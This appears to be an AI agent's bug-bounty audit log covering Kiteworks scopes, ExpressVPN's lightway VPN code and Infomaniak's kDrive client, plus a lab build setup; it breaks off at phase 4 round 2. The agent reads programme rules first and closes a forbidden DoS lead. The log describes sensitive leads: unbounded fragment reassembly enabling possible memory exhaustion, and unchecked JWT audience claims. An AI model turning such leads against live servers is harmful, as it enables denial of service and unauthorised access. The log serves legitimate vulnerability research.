| **Kiteworks** | **$50,000** | **4** | **target** |
| TeamViewer | $10,000 | 1 | the download *page*, not the client — out |
| HARMAN International | $4,000 | 0 | websites only |

Kiteworks, in full:

```text
[challenge]                  Crown Jewel Heist
[web-application]            Kiteworks Core
[web-application]            Email Protection Gateway (EPG)
[web-application]            Managed File Transfer (MFT)
[web-application]            Secure Data Forms (SDF)
[web-application]            API Playground
[mobile-application-android] Kiteworks Android App
[mobile-application-ios]     Kiteworks iOS App
[application]                Kiteworks for Desktop
[application]                Kiteworks Desktop Client 2.0
[application]                Kiteworks for Outlook Desktop
[application]                Kiteworks for Office Desktop
```

**Four desktop-application scopes, and two of them are plug-ins that run inside Outlook and
Office.**

## Why that is the right target for this phase

| property | why it matters |
|---|---|
| it is desktop software, installed and executed | the layer YG asked to drop to |
| it runs **inside** another process | shared address space with a mail client that parses hostile attachments |
| it consumes untrusted input by design | attachments, documents, server responses |
| it is a *client* | trusted by the server it talks to, and often less hardened than the server |
| the programme is public and pays | $50,000 ceiling, no guessing about whether it is wanted |

**"Kiteworks for Outlook Desktop" is a plug-in that loads into Outlook and handles attachments**
**from whoever sends them.** That is a native-code attack surface reachable by an email, which is
the definition of a target worth auditing.

## What this round did not establish

| claim | state |
|---|---|
| Kiteworks has four desktop scopes | **measured, from the programme API** |
| the programme pays up to $50,000 | **measured** |
| the plug-ins parse attacker-controlled input | **unmeasured — inferred from what an Outlook plug-in is** |
| the programme's rules allow this work | **unmeasured — README not yet read** |
| the installers are obtainable without an account | **unmeasured** |

**The last two are the next round's work, and the second-to-last is the one that can close this
direction without warning.** A programme that restricts analysis to named researchers, or forbids
client-side testing, would make everything above moot. **Read the policy before touching the
software.**

# Phase 3 — round 2: Kiteworks is technically open and economically dead

## The policy, read before touching anything

```text
public                       True      no named-researcher restriction
bounty                       True
report_submission_cost       5
account_access               a hosted test environment at ywh-kw-public.bounty.kiteworks.dev,
                             sign-up with a YesWeHack alias, no admin access
out_of_scope                 only the listed targets are in scope; unlisted ones pay nothing
```

**Nothing in the rules forbids client-side or desktop testing.** The direction was open.

## The measurement that closed it

Every scope carries an `asset_value`, and the programme publishes a reward grid per tier:

```text
VERY_LOW   low $50    medium $100   high $300    critical $500
LOW        low $500   medium $1000  high $3000   critical $10000
MEDIUM     low $500   medium $2500  high $8000   critical $17500
HIGH       low $500   medium $3000  high $10000  critical $25000
CRITICAL   low $0     medium $0     high $0      critical $50000
```

And the four desktop scopes:

```text
Kiteworks for Desktop            VERY_LOW
Kiteworks Desktop Client 2.0     VERY_LOW
Kiteworks for Outlook Desktop    VERY_LOW
Kiteworks for Office Desktop     VERY_LOW
Kiteworks Core (web)             HIGH
```

**A critical remote code execution in the Outlook plug-in pays $500. A critical in the web
application pays $25,000. Fifty to one, in favour of the web application.**

**YG's rule is 「報酬がないものはいらない」, and $500 for native-code RCE does not clear it.**

## The corrected survey: all 54 bounty programmes, exact scope type

```text
true `application`-type scopes (not `web-application`)     19
asset value distribution   CRITICAL 1, HIGH 12, MEDIUM 2, VERY_LOW 4
```

| tier | critical reward | programme | scope |
|---|---|---|---|
| CRITICAL | $10,000 | TeamViewer | `https://www.teamviewer.com` — the download page, not the client |
| HIGH | $3,500 | Infomaniak | `https://github.com/Infomaniak…` — source |
| **HIGH** | **$2,500** | **ExpressVPN** | **`Any Applications under https://github.com/ExpressVPN…`** |
| HIGH | $1,250 | Private Internet Access ×4 | `Applications/Extensions un…` |
| HIGH | $1,250 | CyberGhost ×4 | `Applications/Extensions un…` |
| HIGH | $1,200 | IMOU | app/easy4ipcloud |
| VERY_LOW | $500 | Kiteworks ×4 | the desktop clients |

## What that changes

**ExpressVPN's desktop scope points at a GitHub organisation — and `expressvpn/lightway` was
already cloned and read in phase 2 round 9:** 156 Rust files, 39,391 lines, one `unsafe` block
(`gso.rs:76`, guarded with length and alignment checks), 64 panics mostly under `#[cfg(test)]`,
and two `unreachable!()` arms that cannot fire.

**That was a precondition count, not an audit** — I wrote so at the time. Now it is a HIGH-value
asset worth $2,500 for a critical, with source available and already on disk.

| claim | state |
|---|---|
| Kiteworks permits desktop testing | **measured** |
| Kiteworks pays $500 for a critical desktop bug | **measured, from its own grid** |
| 19 desktop application scopes exist across 54 bounty programmes | **measured, exact type match** |
| ExpressVPN's desktop scope is HIGH at $2,500 | **measured** |
| lightway's 39k lines have been audited | **FALSE — only counted, phase 2 round 9** |

# Phase 3 — round 3: lightway's fragment map has no per-packet bound, and the outbound path does

## Scope, read before touching code

```text
https://github.com/expressvpn/lightway      scope_type=other  asset_value=HIGH
https://github.com/expressvpn/wolfssl-rs    scope_type=other  asset_value=HIGH
Any Applications under https://www.expressvpn.com/latest   application  HIGH
out_of_scope: "All domains or subdomains not listed"  — GitHub IS listed
```

**My refutation condition was "if the GitHub source is out of scope, close the direction." It is
in scope, at HIGH, worth $2,500 for a critical.** The direction stays open.

## The surface, counted

```text
Rust files     156
lines       39,391
crates      lightway-core, -client, -server, -boring, -expresslane, -app-utils

files with the most slice/offset/parse operations:
  fragment_map.rs 74   session.rs 51   gso.rs 48   borrowed_bytesmut.rs 35   batch_receive.rs 34
```

**`fragment_map.rs` — IP fragment reassembly — is the densest parsing surface in the crate.**

## What the code does correctly

| defence | where |
|---|---|
| packet-ID count bounded | `LruCache<u16, FragmentedPacket>` with `DEFAULT_MAX_ENTRIES = 4096` |
| empty fragments rejected | `if frag.data.is_empty() { return Err(Empty) }` |
| overlaps rejected | `if frag.end_offset() > curr.start && frag.start_offset() < curr.end()` |
| out-of-order fragments handled | `insert(idx, …)` for non-contiguous-before |
| last-fragment-before-tail rejected | `FragmentMapError::LastFragmentBeforeCurrentTail` |
| panic in `add_wire_frag` unreachable | the caller's two conditions map exactly onto its two branches |

**That is careful code, and the panic I found first is defensive, not a bug.**

## The asymmetry

```rust
// OUTBOUND — connection.rs:1427
if self.connection_type.is_datagram()
    && data.len() > wire::Data::maximum_packet_size_for_plpmtu(self.outside_mtu) {
    return Err(ConnectionError::InvalidInsidePacket(InvalidPacketError::InvalidPacketSize));
}

// INBOUND fragment — connection.rs:2668
match self.fragment_map.add_fragment(frag) {
    FragmentMapResult::Complete(data) => {
        self.handle_outside_data_bytes(data, is_encoded)?;   // no size check
        Ok(())
    }
```

`handle_outside_data_bytes` (connection.rs:2574) forwards straight to `send_to_inside` or the
decoder. **There is no `maximum_packet_size_for_plpmtu` check on a reassembled packet.**

## The unbounded quantity

```text
OFFSET_MASK = 0x1fff, OFFSET_SHIFT = 3   ->  offsets 0 .. 65528 in steps of 8  =  8192 slots
fragments: Vec<Fragment>                 ->  never checked against any length
LRU bounds packet IDs (4096), not fragments per ID
```

**A peer can therefore fill one packet ID with up to 8192 non-overlapping 1-byte fragments, and
hold 4096 such IDs.**

## What I have and have not established

| claim | state |
|---|---|
| no bound on `fragments.len()` per packet ID | **measured, by reading the whole file** |
| no size check on the reassembled packet | **measured, connection.rs:2668 → 2574** |
| the outbound path does check size | **measured, connection.rs:1427** |
| reachable only after handshake | **measured — `State::Online` required at 2665** |
| 8192 fragments fit in one ID | **measured — from the offset mask** |
| memory per fragment | **unmeasured — depends on allocator; ~100 B estimated, not observed** |
| a server actually holds 4096 IDs × 8192 fragments | **unmeasured — no running instance** |
| `lightway-server` bounds connections or memory elsewhere | **unmeasured — not read** |
| this is a reportable vulnerability | **unmeasured — and I will not score it until reachability is shown** |

**Per the seventh step, no CVSS score is produced this round.** A score would need the impact
inputs to be measured, and the only thing measured so far is the absence of a bound.

## Why this is a lead and not a finding yet

The difference matters. A missing bound is a *precondition* for a memory-exhaustion DoS. Whether
it is exploitable depends on three things I have not measured: the real per-fragment cost, whether
`lightway-server` caps concurrent connections, and whether an authenticated peer is inside
ExpressVPN's threat model for this programme. **Any of the three could close it.**

# Phase 3 — round 4: the fragment-map lead is closed by the programme's own rules

## The refutation condition, written before the measurement

> "if `lightway-server` bounds connections or memory, the lead closes"

**It closed for a different and better reason.**

## The rule

From the ExpressVPN programme rules, 12,555 characters:

> **"Denial of service (DoS) attacks on ExpressVPN applications, servers, networks or
> infrastructure are strictly forbidden."**

> "Avoid tests that could cause degradation or interruption of our services."

> "Do not use automated scanners or tools that generate large amount of network traffic."

## What that does to the lead

| what I have | what I cannot get |
|---|---|
| a measured absence of any per-packet fragment bound | **reachability** — testing it is forbidden |
| a measured absence of a reassembled-packet size check | **impact** — cannot observe memory growth |
| an 8192-slot offset space | **severity** — cannot score what I cannot measure |

**A DoS finding I am forbidden to validate is a finding I cannot report responsibly.**
Submitting "this might exhaust memory, I did not test it" would be the exact failure this
project has catalogued: a claim whose `not_established` list is longer than its evidence.

**The lead is closed, not abandoned.** It is recorded here as a code-level asymmetry — outbound
packets are size-checked at `connection.rs:1427`, reassembled inbound packets are not — with no
severity attached, because severity was never measured.

## What this also rules out for the rest of the target

**Every remaining idea in `lightway` must be non-DoS.** That eliminates most of what a VPN
protocol offers: resource exhaustion, amplification, connection flooding, CPU burn. What remains:

| surface | still available |
|---|---|
| `lightway-core` authentication / handshake logic | yes — a bypass is not a DoS |
| `gso.rs` `unsafe` block | yes — memory safety is not a DoS |
| `borrowed_bytesmut.rs` (35 parse ops) | yes — if a bug gives disclosure or corruption |
| `lightway-boring`, `wolfssl-rs` crypto | yes — but inherited from upstream |
| fragment reassembly | **no — closed this round** |

## What the four rounds on this target have produced

| round | measurement |
|---|---|
| 1 | 19 desktop-application scopes exist; Kiteworks has 4 |
| 2 | Kiteworks pays $500 for a critical desktop bug; ExpressVPN is HIGH at $2,500 |
| 3 | lightway's fragment map has no per-packet bound while the outbound path does |
| 4 | **the programme forbids DoS testing, closing round 3's lead** |

**No finding yet, and one hypothesis correctly killed by reading the rules rather than by
testing.** That is the procedure working: step 1 says read the policy before touching the target,
and the policy was what closed it.

# Phase 3 — round 5: the authentication path is gated at every step, and expiry is scheduled

## Refutation condition, written first

> "if the state machine is sound at every transition, there is no finding here"

## Precondition, counted

```text
State variants                      Connecting, LinkUp, Authenticating, Online, Disconnecting, Disconnected
`!matches!(self.state, State::Online)` guards in connection.rs   12
transitions into State::Online      connection.rs:2531 (auth success), :2569 (auth response)
auth trait methods with a Denied default                           4
```

## The trust boundary, read end to end

```rust
// connection.rs:2499
match auth.authorize(&auth_request.auth_method, &mut self.app_state) {
    ServerAuthResult::Granted { tunnel_protocol_version, handle } => {
        ...
        *auth_handle = handle;          // 2523
        self.send_frame_or_queue(msg)?;
        self.set_state(State::Online)?; // 2531 — the only way in
        Ok(())
    }
    ServerAuthResult::Denied => {
        self.send_auth_failure();
        Err(ConnectionError::AccessDenied)   // state untouched
    }
}
```

**`Denied` cannot reach `Online`.** The state change is inside the `Granted` arm and nowhere
else.

## Expiry, the part that usually goes missing

A common shape of bug is: the token is checked once, the handle is stored, and nothing ever
re-checks it. Here the chain is complete:

| step | where |
|---|---|
| handle stored on grant | `connection.rs:2523` |
| `authentication_expired()` consults `handle.expired()` | `connection.rs:995-1005` |
| the server calls it and disconnects | `connection_manager.rs:582-593` |
| **that function is scheduled** | `connection_manager.rs:349-352`, `spawn_periodic_task(CONNECTION_AUTH_EXPIRATION_INTERVAL, …)` |

```rust
conn_manager.spawn_periodic_task(
    CONNECTION_AUTH_EXPIRATION_INTERVAL,
    Self::evict_expired_connections,
);
```

**Three tasks are spawned this way** — idle eviction, auth expiry, pending-session cleanup — each
with `MissedTickBehavior::Skip` and a `Weak` reference so the manager can be dropped cleanly.

## One behaviour worth naming, which is not a bug

In aggressive connection mode the server processes an auth request while already `Online` (the
comment explains why: the first reply may have been lost). If that repeat request is `Denied`,
the function returns `AccessDenied` but **the connection stays `Online` with its previous
`auth_handle`**.

**That is correct.** The earlier authentication is still valid; a later failed re-authentication
does not retroactively invalidate it. The handle's own `expired()` governs.

## Result

| claim | state |
|---|---|
| `Denied` cannot transition to `Online` | **measured** |
| every action requiring a tunnel checks `State::Online` | **measured, 12 guards** |
| authentication expiry is enforced by a scheduled task | **measured, 4 links** |
| the 4 default-deny trait methods deny by default | **measured, by reading** |
| the auth path contains a bypass | **not found — and absence of evidence, not evidence of absence** |
| `lightway-server`'s own `ServerAuth` implementation is correct | **unmeasured — it is in the server crate, not read** |

## Two leads examined, two closed

| round | lead | closed by |
|---|---|---|
| 3 | no bound on fragment reassembly | round 4: the programme forbids DoS testing |
| 5 | auth state machine | **sound — no bypass found** |

**Reading a correct system carefully produces no finding, and that is the expected result of
reading a correct system carefully.** The value so far is the map: which surfaces exist, which are
gated, and which the programme's own rules exclude.

# Phase 3 — round 6: the server's auth back-end is a documented reference implementation

## Precondition, counted

```text
lightway-server auth trait implementations     1  (auth.rs:111, plus a StubAuth in tests)
authorize_* methods implemented                2  (user_password, token); 2 more default to Denied
JWT library                                    jsonwebtoken 11.0.0, feature aws_lc_rs
password library                               pwhash 1.0.0
```

## Lead 1 — password hashing. Closed by documentation.

`auth.rs:127` calls `pwhash::unix::verify(password, hash)`. The `pwhash` crate accepts the
`htpasswd` family, which **includes DES crypt — 8-character truncation, 25 iterations, salt 12
bits.** That would be a serious weakness if it were the intended deployment.

**The README states it is not:**

> [!CAUTION]
> "The widely used but basic `htpasswd(1)` username / password database format was chosen here to
> provide an easy-to-setup **reference implementation** of Lightway. Users are encouraged to
> **modify this implementation with more advanced username / password authentication mechanisms
> and their own choice of password hashing algorithms** to suit their security needs."

And the documented setup path uses bcrypt, not DES:

```console
$ htpasswd -B -c lwpasswd my_user
my_user:$2y$05$V6da9E.ys3QUnhgAfSGm6eM5dhkHa6Oc90kKNpb8bmcCgPsreU7Sa
```

**`-B` is bcrypt, cost 05.** The README also warns that Apache MD5 is unsupported and tells the
reader to pick `-B`, `-2` or `-5`. A deployment that followed the instructions is not using DES.

**Closed: a documented, deliberate, replace-me reference component.**

## Lead 2 — JWT claim validation. Also documented, but the property is worth naming.

```rust
fn token_from_reader(mut r: impl Read) -> Result<(DecodingKey, Validation)> {
    let decoding_key = DecodingKey::from_rsa_pem(&decoding_key)?;
    let validation = Validation::new(Algorithm::RS256);
    Ok((decoding_key, validation))
}

match jsonwebtoken::decode::<serde_json::Value>(token, decoding_key, token_validation) {
    Ok(_) => ServerAuthResult::Granted { .. },      // claims discarded
    Err(err) => ServerAuthResult::Denied,
}
```

| property | state |
|---|---|
| algorithm pinned to RS256 | **yes — `Validation::new(Algorithm::RS256)`** |
| algorithm confusion (HS256 with the RSA public key) rejected | **yes — tested at auth.rs:332-333** |
| expired token rejected | **yes — `json!({})` with no `exp` is Denied, tested at auth.rs:331** |
| `aud` / `iss` / `sub` validated | **no — the claims are discarded** |

**The README says so directly:** *"Any JWT with algorithm type RS256 signed with the corresponding
private key will be authorized to connect."*

**That is a token-confusion surface**: if an operator points this at a key that also signs tokens
for another service, a token minted for that service opens the VPN. It is not a bug in the code —
the code does what the documentation promises — and demonstrating impact would require knowing how
ExpressVPN itself configures the key, which I cannot see.

## Result

| claim | state |
|---|---|
| the server implements only user/password and JWT auth | **measured** |
| the other two methods deny by default | **measured** |
| the documented password path uses bcrypt | **measured** |
| DES crypt is reachable only if an operator creates a DES hash | **measured — and the README discourages it** |
| JWT `aud`/`iss` are not validated | **measured** |
| that omission is exploitable in ExpressVPN's deployment | **unmeasured — configuration not observable** |
| `lightway-server` is production infrastructure | **FALSE per its own README — "reference implementation"** |

## Three leads, three closed

| round | lead | closed by |
|---|---|---|
| 3 | no bound on fragment reassembly | the programme forbids DoS testing |
| 5 | auth state machine | sound — no bypass |
| 6 | weak password hashing / JWT claims | **documented reference implementation; no observable impact** |

# Phase 3 — round 7: the core library's only unsafe block is correct, and the rest is out of core

## Precondition, counted — the whole repository, not a sample

```text
unsafe occurrences outside test code, by crate:
  lightway-core            1     gso.rs:76
  lightway-boring         11     OpenSSL FFI (session, context, debug)
  lightway-app-utils      55     cmsg/iovec, iouring, tun, Windows IP helper, macos DNS
  lightway-client         20     Windows event/IP, macos DNS, batch receive
  lightway-server         12     UDP batch receive, send queue, SockAddr
  lightway-expresslane     0
```

**The library that ExpressVPN's clients actually link is `lightway-core`, and it contains exactly
one `unsafe` block.** Everything else is platform glue in the application crates.

## The block

```rust
pub fn from_bytes(buf: &[u8]) -> std::io::Result<&Self> {
    if buf.len() < VIRTIO_NET_HDR_LEN {
        return Err(std::io::Error::new(InvalidInput, "buffer too short for VirtioNetHdr"));
    }
    let ptr = buf.as_ptr();
    if ptr.align_offset(std::mem::align_of::<VirtioNetHdr>()) != 0 {
        return Err(std::io::Error::new(InvalidInput, "buffer not aligned for VirtioNetHdr"));
    }
    // SAFETY: We verified length and alignment. VirtioNetHdr is repr(C)
    // with no padding, and the returned lifetime is tied to `buf`.
    unsafe { Ok(&*(ptr as *const VirtioNetHdr)) }
}
```

| requirement for the cast to be sound | satisfied |
|---|---|
| `buf` at least `VIRTIO_NET_HDR_LEN` bytes | checked, returns `Err` |
| `buf` aligned for `VirtioNetHdr` | checked with `align_offset`, returns `Err` |
| no padding in the target type | documented — `repr(C)`, no padding |
| returned reference cannot outlive the buffer | **elided lifetime ties `&Self` to `&[u8]`** |
| the SAFETY comment is accurate | **yes — it names exactly the two checks performed** |

**There is nothing to report here.** The checks are the two that the cast requires, and the
lifetime is enforced by the signature rather than by a comment.

## What the count itself establishes

**39,391 lines, one `unsafe` in the linked library.** The remaining 98 `unsafe` occurrences are in
crates that wrap C APIs where `unsafe` is unavoidable, and they are not what ExpressVPN ships to
users as the protocol implementation.

| claim | state |
|---|---|
| `lightway-core` has exactly one `unsafe` block | **measured — repo-wide grep** |
| that block validates length and alignment | **measured** |
| its SAFETY comment matches the code | **measured** |
| the other 98 `unsafe` sites are sound | **unmeasured — 98 sites across 5 crates** |
| memory safety is not a productive direction here | **partly measured — core is clean; app crates are not read** |

## Four leads, four closed

| round | lead | closed by |
|---|---|---|
| 3 | no bound on fragment reassembly | the programme forbids DoS testing |
| 5 | auth state machine | sound — no bypass |
| 6 | weak password hashing / JWT claims | documented reference implementation |
| 7 | `unsafe` in the core library | **one block, and it is correct** |

**The pattern is now clear and worth stating plainly: this is a small, carefully written library**
**whose defensive decisions are visible in the code and whose limitations are documented in the
README.** Finding a defect in it will not come from looking for missing checks in the obvious
places, because the obvious places have them.

# Phase 3 — round 8: the buffer cursor asserts but does not bound, and every caller bounds it

## The lead

`BorrowedBytesMut::commit_and_split_to(cnt)` guards the *commit* but not the *count*:

```rust
pub(crate) fn commit_and_split_to(&mut self, cnt: usize) -> BytesMut {
    assert!(!self.committed, "recommitting a BorrowedBytesBuf");
    self.committed = true;
    self.bytes.advance(self.cursor);
    self.cursor = 0;
    self.bytes.split_to(cnt)          // panics if cnt > len
}
```

`split_to` panics when `cnt` exceeds the remaining length. **A network-controlled `cnt` reaching
this line would be a remote panic — a DoS.** That is the shape worth checking.

## Precondition, counted

```text
call sites outside the file's own tests      3
  wire/server_config.rs:44
  wire/data_frag.rs:111
  wire/data.rs:57
```

## All three, with the guard shown

```rust
// server_config.rs
if buf.len() < 2 { return Err(InsufficientData) };
let data_len = buf.get_u16() as usize;
if data_len > Self::MAX_SERVER_CONFIG_BYTES { return Err(FieldTooLarge) }   // explicit cap
if buf.len() < data_len { return Err(InsufficientData) }                    // bound
let data = buf.commit_and_split_to(data_len);

// data_frag.rs
if buf.len() < Self::WIRE_OVERHEAD { return Err(InsufficientData) };
let data_len = buf.get_u16() as usize;
if buf.len() < data_len { return Err(InsufficientData) }                    // bound
let data = buf.commit_and_split_to(data_len);

// data.rs
if buf.len() < Self::WIRE_OVERHEAD { return Err(InsufficientData) };
let data_len = buf.get_u16() as usize;
if buf.len() < data_len { return Err(InsufficientData) }                    // bound
let data = buf.commit_and_split_to(data_len);
```

**Every caller reads the length, then checks it against the buffer before committing.** The
assert in the callee is a development aid, and the actual bound lives at the call site.

## Result

| claim | state |
|---|---|
| `commit_and_split_to` does not bound `cnt` | **measured — true** |
| all 3 production callers bound it first | **measured** |
| a network-controlled `cnt` can reach the split unguarded | **false — 3 of 3 guard it** |
| `server_config` additionally caps the field | **measured — `MAX_SERVER_CONFIG_BYTES`** |
| the panic is reachable from the network | **unmeasured — would need a caller I have not found** |

## Five leads, five closed

| round | lead | closed by |
|---|---|---|
| 3 | no bound on fragment reassembly | the programme forbids DoS testing |
| 5 | auth state machine | sound — no bypass |
| 6 | weak password hashing / JWT claims | documented reference implementation |
| 7 | `unsafe` in the core library | one block, correct |
| 8 | unbounded split in the cursor type | **3 of 3 callers bound it** |

## The shape of this target, now measurable

Five hypotheses, each a plausible defect class, each closed by reading the code that would have
to be wrong. **In every case the defence was present and deliberate.**

That is not a reason to stop — it is a reason to change what I am looking for. **The remaining
question is not "is there a missing check" but "is there a check that is present and wrong"** —
a logic error in a place that looks defended. Those do not show up by reading for absence.

# Phase 3 — round 9: what the tests claim, and one property they do not

## The hypothesis I had to kill first

`connection.rs` is 3,070 lines with 12 test attributes — the thinnest ratio in the crate. **The
obvious conclusion is "the state machine is untested".**

**That conclusion would have been wrong, and round 23 of phase 2 is the reason I checked.**

```text
unit tests inside lightway-core src      504
integration tests in tests/*.rs           42   (28 of them in tests/connection.rs, 1,158 lines)
total                                    546
```

And of the 12 in `connection.rs`, 9 test one subsystem — the expresslane degradation strikes
(`consecutive_bad_windows_degrade`, `good_window_drains_one_strike`, `strikes_saturate_instead_of_wrapping`, …). The state machine is exercised in `tests/connection.rs` instead.

**A file with few inline tests is not a file with few tests.**

## What the 28 integration tests claim

```text
test_datagram_connection / test_stream_connection          the happy path, both transports
test_datagram_connection_versioned_token                   auth variants
test_stream_connection_versioned_token
inside_pkt_codec_stall_triggers_codec_downgrade            failure handling
zero_stats_readings_degrade_as_total_loss                  degradation
failed_local_readings_skip_briefly_then_degrade
peer_that_stops_reporting_degrades
pmtud_reports_status_changes                               path MTU
server_nudge_rotates_both_ends_while_client_is_idle        session rotation
mark_offload_activity_bumps_by_rule                        offload accounting
```

**They claim: the tunnel works, and it degrades correctly when things go wrong.**

## The property they do not claim

```text
places in src producing ConnectionError::InvalidState     22
integration tests asserting InvalidState                   0
```

**Not one test asserts that a packet arriving in the wrong state is rejected.** The guards exist
— twelve `!matches!(self.state, State::Online)` checks — but nothing verifies them.

That is a gap in *claims*, not a vulnerability. It tells me where a defect would go unnoticed,
which is useful only if I find one there.

## One more thing read on the way, which is correct

The error classifier separates transports:

```rust
ConnectionType::Datagram => match self {
    TimedOut | Unauthorized | InvalidMode | AccessDenied | Goodbye => true,   // fatal
    ...
    WireError(UnknownFrameType | InsufficientData | InvalidExpressData
              | ReplayedExpressData | InvalidProtocolVersion(..)) => false,   // ignorable
    WireError(_) => true,                                                     // other wire errors fatal
    InvalidState => false, // "Can be due to out of order or repeated messages"
    DataFragmentError(_) => false,
    ...
}
```

**Auth failures are fatal; malformed-but-survivable wire input is not.** That is the right split for
UDP/DTLS, and the stream branch above it makes everything fatal, which is right for TCP.

## Where this target now stands

| round | hypothesis | outcome |
|---|---|---|
| 3 | fragment reassembly unbounded | closed — DoS testing forbidden |
| 5 | auth state machine bypass | closed — sound |
| 6 | weak password hash / JWT claims | closed — documented reference impl |
| 7 | `unsafe` in core | closed — one block, correct |
| 8 | unbounded cursor split | closed — 3/3 callers bound it |
| 9 | state machine untested | **false** — 28 integration tests |

**Six hypotheses, six closed, zero findings in nine rounds.** The library is 39k lines, one
`unsafe`, 546 tests, and a README that documents its own limitations.

## The decision this round forces

**Reading further into a clean library is the definition of 空回り.** The remaining unread parts
(`plugin.rs`, `cipher.rs`, `expresslane`) are small and peripheral to the protocol.

**There are four other HIGH-value desktop scopes I have not touched**, all at $1,250–$3,500 for a
critical: Private Internet Access (4 scopes), CyberGhost (4 scopes), Infomaniak's GitHub source,
and IMOU. **A fresh target with the same discipline is worth more than a seventh closed hypothesis
on this one.**

# Phase 3 — round 10: Infomaniak desktop-kDrive, chosen by measurement, and its first three checks

## The selection, made on equal criteria rather than sequence

| programme | max | app scopes | GitHub source scopes | DoS forbidden | HIGH critical |
|---|---|---|---|---|---|
| **Infomaniak** | **$7,000** | 2 | **2** | yes | **$3,500** |
| Private Internet Access | $1,250 | 5 | 0 | yes | $1,250 |
| CyberGhost | $1,250 | 5 | 0 | yes | $1,250 |
| IMOU | $1,200 | 2 | 0 | yes | $1,200 |

**All four forbid DoS. Only Infomaniak publishes source in scope.** It also pays nearly three times
what the others pay for a critical.

```text
application  HIGH    https://github.com/Infomaniak/desktop-kDrive
application  MEDIUM  https://github.com/Infomaniak/desktop-kChat
```

## The rule that governs how a finding must be shown

> "Findings on desktop and mobile applications are eligible only if demonstrated **end to end on
> the build currently distributed to users**. Local builds and standalone harnesses are legitimate
> research starting points, but testing and demonstration [must be on the distributed build]."

**Source reading is explicitly permitted as the starting point.** Demonstration is not.

Also excluded up front, which saves a wasted round:

> "absolute paths and directory traversal in symlinks … Only the link itself is synchronized, not
> the targeted file content"

## Precondition, counted

```text
src C++ (.cpp + .h)      853 files   113,687 lines
Swift                      513 files
C#                         214 files
modules: libsyncengine, libcommonserver, libcommon, gui4, server, manualupdater
```

## Check 1 — the named pipe. Measured, then dismissed.

`pipecommserver.cpp:200` creates the pipe with **`nullptr` security attributes**, and the file has
**zero references to SECURITY, DACL or SID**. That looks like a finding until the next question is
asked.

```text
runas / ShellExecute runas / requireAdministrator / highestAvailable   no matches anywhere
CreateService / InstallService                                        no matches anywhere
kDrive_launcher.bat:  start kDrive.exe  /  start kDrive_client.exe    no elevation
```

**Both ends of the pipe run as the invoking user.** A same-user process that connects to it gains
nothing it did not already have. **There is no privilege boundary here to cross, so the default
DACL is not a vulnerability.** The observation is recorded and carries no severity.

## Check 2 — the update path. Measured, and it is correct.

`osupdater_win.cpp` (70 lines) downloads, then:

```cpp
if (!verifyChecksum(filepath, versionInfo.downloadUrl, outMessage)) {
    return false;
}

if (!DigitalSignatureChecker_win(filepath).isSignatureValid()) {
    outMessage = QObject::tr("Installer verification failed. The file may be corrupted.");
    return false;
}

QProcess::startDetached(program, QStringList{QStringLiteral("/S"), QStringLiteral("/launch")});
```

**Checksum *and* Authenticode signature, both, before the installer runs.** An unsigned or
substituted installer cannot be launched by this path.

| claim | state |
|---|---|
| the pipe has default security attributes | **measured** |
| nothing in the repository elevates privilege | **measured — 4 patterns, 0 matches** |
| therefore the DACL is not a boundary crossing | **measured** |
| the updater verifies a checksum | **measured** |
| the updater verifies an Authenticode signature | **measured** |
| `DigitalSignatureChecker_win` itself is correct | **unmeasured — not read** |
| `verifyChecksum` fetches the expected hash securely | **unmeasured — not read** |
| the sync engine is sound | **unmeasured — 113k lines, not read** |

## Where the search goes next

**Two checks, two defences found.** The remaining surface is the sync engine itself: 113,687 lines
that parse server responses and write to the local filesystem. **That is where an attacker-controlled
or compromised server meets a local path**, and it is the only part of this target where the
inputs are not under the user's control.

**Path handling is partly excluded by the rules** (symlinks), which narrows it further: what
remains is the interpretation of server-supplied names and metadata, and the operations built
from them.

# Phase 4 — round 1: the lab exists, and the first thing it corrected was my own instrument

## What the lab is

```text
192.168.182.151   dsh / root via passwordless sudo
Ubuntu 24.04.5    kernel 6.8.0-147   2 cores   7.9 GB   48 GB (39 free)
access            kataha/lab.py  run / sudo / put / get
```

## The delegation tools, working

```text
subagent          function
subagent_fork     function
subagent_sol      function    gpt-6.1-sol
subagent_kimi     function    kimi-k3.1-pro
subagent_vision   function    deepseek-v4-flash-vision-exp
```

All five present after the harness restart. Two things were required and neither was documented
where I first looked:

1. **A new plugin must sit inside an `insert:` list.** A top-level `- id: tool-subagent-sol` entry
   is silently ignored even though the YAML validates. `- insert:` then a list, then the entries.
2. **Every delegation call needs `description` as well as `prompt`**, or it fails with
   `missing required property "description"`.

A delegation returns `{"kind":"activation","subagentId":"..."}` at once and reports back later —
it is not a blocking call, and its return value is not the answer.

## Instrument defect, caught before it became a claim

My first probe reported **`apt-failed`**, which would have meant the lab cannot install anything and
the whole build idea was dead. The probe was:

```text
timeout 30 apt-get -qq update >/dev/null 2>&1 && echo apt-ok || echo apt-failed
```

Re-running it without `-qq` and without the redirect:

```text
Hit:1 http://security.ubuntu.com/ubuntu noble-security InRelease
Hit:2 http://jp.archive.ubuntu.com/ubuntu noble InRelease
Hit:3 http://jp.archive.ubuntu.com/ubuntu noble-updates InRelease
Hit:4 http://jp.archive.ubuntu.com/ubuntu noble-backports InRelease
Reading package lists...
status 0
```

**`apt` was working the whole time.** The `-qq` flag suppresses its output, and the shell's
`|| echo` branch fired on something other than apt's exit status — the same class of error as
round 23 of phase 2: a quiet command read as a failed one.

**Had I stopped at the first reading, the conclusion would have been "the lab cannot install
toolchains", and it would have been wrong.**

## The toolchain, installed

```text
$ sudo apt-get install -y build-essential cmake pkg-config git python3-pip
status 0

g++ (Ubuntu 13.3.0-6ubuntu2~24.04.1) 13.3.0
cmake version 3.28.3
GNU Make 4.3
git 2.43.0
```

The lab can now compile C++20 and run CMake — the precondition for every build-based measurement
in this phase.

| claim | state |
|---|---|
| the lab is reachable over SSH with key auth and passwordless sudo | **measured** |
| it has outbound network | **measured — DNS resolves, HTTPS returns, apt hits four suites** |
| apt installs packages | **measured — build-essential landed** |
| g++ 13.3 handles C++20 | **measured — version string; no kDrive TU compiled yet** |
| kDrive builds here | **unmeasured — Qt6 absent, needs ~1 GB of packages** |
| the four delegation tools work | **measured — all four started and two replied** |

## The decision this forces

kDrive needs Qt6 (`qt6-base-dev`, `qt6-tools`, plus its conan graph). On 2 cores and 8 GB that is
plausibly an hour of build time for 113,687 lines, with a real chance of failing on a missing
dependency.

**The honest ordering is to measure that cost before paying it.** A cheaper first subject exists:
`lightway` is Rust, its dependency graph is self-contained, and `cargo build` on 39,391 lines will
either succeed or fail in minutes rather than hours.

# Phase 4 — round 2: lightway builds and its 563 tests pass in the lab

## Why this target first

